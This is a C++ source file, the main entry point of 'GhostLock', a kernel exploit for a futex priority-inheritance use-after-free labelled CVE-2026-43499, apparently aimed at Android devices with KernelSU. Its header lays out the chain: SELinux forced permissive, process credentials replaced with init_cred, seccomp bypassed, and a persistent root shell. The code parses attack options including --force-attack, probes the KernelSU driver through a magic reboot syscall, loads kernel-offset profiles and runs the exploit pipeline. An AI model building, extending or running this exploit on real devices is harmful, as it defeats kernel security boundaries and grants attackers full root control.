/*
 * GhostLock — CVE-2026-43499 futex PI UAF exploit
 *
 * W1: SELinux permissive -> W2: cred = init_cred -> W3: seccomp bypass ->
 * independent root shell: ksud late-load + module watch.
 *
 * This translation unit is the thin adapter: parse, run the stage sequence and
 * map the outcome to the process exit code. Setup, attack primitives, victim
 * protocol and stage policy live in their own units under ghostlock::attack,
 * ghostlock::session::victim, ghostlock::race and ghostlock::session::stages.
 */

#include "common.h"

#include "profile/entry.h"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"
#include "route/orchestrator.hpp"

#include <array>
#include <cerrno>
#include <cstdint>
#include <memory>
#include <string>
#include <string_view>

#include <csignal>
#include <csetjmp>

#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <unistd.h>

using namespace ghostlock;

namespace {

/* KernelSU v3.3.1 hands out its driver descriptor from the reboot(2) hook
 * (uapi/supercall.h: magic 0xDEADBEEF / 0xCAFEBABE) and serves supercalls as
 * ioctl on it; libkernelsu.so (the JNI bridge the management screen uses) takes
 * the same route. Probing it here runs in the exact context the app runs in —
 * same uid, same inherited app seccomp filter — so a zeroed bridge can be told
 * apart from a bridge the kernel refuses. */
struct ksu_get_info_cmd {
    uint32_t version;
    uint32_t flags;
    uint32_t features;
    uint32_t uapi_version;
};

constexpr uint32_t kKsuInstallMagic1 = 0xDEADBEEF;
constexpr uint32_t kKsuInstallMagic2 = 0xCAFEBABE;
constexpr unsigned long kKsuIoctlGetInfo = _IOR('K', 2, struct ksu_get_info_cmd);

/* The app's seccomp filter answers disallowed syscalls with SECCOMP_RET_TRAP,
 * and bionic's SIGSYS handler turns that into a failure the caller can see — but
 * only while that handler is installed. A child that exec'd our binary starts
 * with it (a blocked reboot(2) terminated the process with SIGSYS, exitValue
 * 128+31, before this guard existed), so catch it here and report "blocked"
 * instead of dying. Kept as file scope because a signal handler cannot take
 * context, and reset immediately after the one syscall that needs it. */
volatile sig_atomic_t g_probe_sigsys = 0;
sigjmp_buf g_probe_sigsys_jmp;

void probe_sigsys_handler(int32_t) {
    g_probe_sigsys = 1;
    siglongjmp(g_probe_sigsys_jmp, 1);
}

void probe_ksu_driver() {
    int32_t fd = -1;
    long reboot_rc = -1;
    int32_t reboot_errno = 0;

    struct sigaction handler = {};
    struct sigaction previous = {};
    handler.sa_handler = probe_sigsys_handler;
    handler.sa_flags = static_cast<int32_t>(SA_NODEFER | SA_RESETHAND);
    sigemptyset(&handler.sa_mask);
    sigaction(SIGSYS, &handler, &previous);
    if (sigsetjmp(g_probe_sigsys_jmp, 1) == 0) {
        errno = 0;
        reboot_rc = syscall(SYS_reboot, kKsuInstallMagic1, kKsuInstallMagic2, 0, &fd);
        reboot_errno = errno;
    }
    sigaction(SIGSYS, &previous, nullptr);

    ksu_get_info_cmd info = {};
    long ioctl_rc = -1;
    int32_t ioctl_errno = 0;
    if (fd >= 0) {
        errno = 0;
        ioctl_rc = ioctl(fd, kKsuIoctlGetInfo, &info);
        ioctl_errno = errno;
        close(fd);
    }
    pr_info("ksu driver probe: blocked=%d reboot=%ld errno=%d fd=%d ioctl=%ld ioctl_errno=%d version=%u uapi=%u flags=0x%x\n",
            static_cast<int32_t>(g_probe_sigsys), reboot_rc, reboot_errno, fd, ioctl_rc, ioctl_errno,
            info.version, info.uapi_version, info.flags);
}

} // namespace


int main(int argc, char **argv) {
    try {
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{
            static_cast<uint16_t>(runtime::FrontendKind::RootChild),
            static_cast<uint16_t>(runtime::BackendKind::Cve2026_43499),
            0,
        };

        bool app_call = false;
        bool force_attack = false;
        bool status_record = false;
        const char *prebuilt_path = nullptr;
        const char *dump_dir = nullptr;
        for (int32_t i = 1; i < argc; i++) {
            if (std::string_view(argv[i]) == "--sys-app-call") {
                app_call = true;
            } else if (std::string_view(argv[i]) == "--force-attack") {
                force_attack = true;
            } else if (std::string_view(argv[i]) == "--enable-status-record") {
                status_record = true;
            } else if (std::string_view(argv[i]) == "--load-prebuilt-profile" &&i + 1 < argc) {
                prebuilt_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--dump-kernel-log" && i + 1 < argc) {
                dump_dir = argv[++i];
            } else {
                pr_error("usage: %s [--sys-app-call | --load-prebuilt-profile <bin>]"
                " [--dump-kernel-log <dir>] [--force-attack] [--enable-status-record]\n", argv[0]);
                return 1;
            }
        }
        if (app_call && prebuilt_path) {
            pr_error("choose one entrypoint\n");
            return 1;
        }
        if (status_record && !app_call) {
            pr_error("--enable-status-record requires --sys-app-call\n");
            return 1;
        }
        support::run_state::configure(status_record);
        probe_ksu_driver();

        int32_t loaded;
        if (prebuilt_path != nullptr) {
            loaded = profile_entry::read_glk1_file(prebuilt_path, &decoded, release_buf.data(), release_buf.size(), &ids);
        } else if (app_call) {
            loaded = status_record
                         ? profile_entry::read_glk1_frame_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids)
                         : profile_entry::read_glk1_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids);
        } else {
            pr_error("no entrypoint: pass --sys-app-call or --load-prebuilt-profile <bin>\n");
            return 1;
        }
        if (loaded != 0) {
            pr_error("cannot load profile\n");
            throw FatalError{};
        }

        auto &session = session::g_exploit_session;
        /* The component selection comes from the wire; the route field is the
         * fallback when a middleware id was not carried. */
        if (ids.middleware == 0) {
            ids.middleware = static_cast<uint16_t>(decoded.route_kind());
        }
        const runtime::ComponentSelection selection{
            static_cast<runtime::FrontendKind>(ids.frontend),
            static_cast<runtime::BackendKind>(ids.backend),
            static_cast<runtime::MiddlewareKind>(ids.middleware),
        };
        if (!runtime::selection_supported(selection)) {
            /* Known-but-unavailable ids land here (unknown ids were rejected at
             * decode time), with the three dimensions named for diagnosis. */
            const std::string frontend(runtime::frontend_name(selection.frontend));
            const std::string backend(runtime::backend_name(selection.backend));
            const std::string middleware(runtime::middleware_name(selection.middleware));
            pr_error("unsupported component selection: frontend=%s backend=%s middleware=%s\n",
                     frontend.c_str(), backend.c_str(), middleware.c_str());
            throw FatalError{};
        }
        /* Batch 4 (D1=B): the orchestrator dispatches the catalogued pipeline
         * directly (backend steps + frontend handoff). DiagnosticStop is a
         * successful early stop (objective already met), not a full run. */
        const runtime::RunResult result = runtime::run_orchestrated_pipeline(
            session, selection, decoded, dump_dir, force_attack);
        switch (result.code) {
            case runtime::RunCode::Rejected:
                pr_error("orchestrator rejected the component selection\n");
                throw FatalError{};
            case runtime::RunCode::Failed:
                return 1;
            case runtime::RunCode::Completed:
            case runtime::RunCode::DiagnosticStop:
                return 0;
        }
        throw FatalError{};
    } catch (const FatalError &) {
        return 1;
    }
}
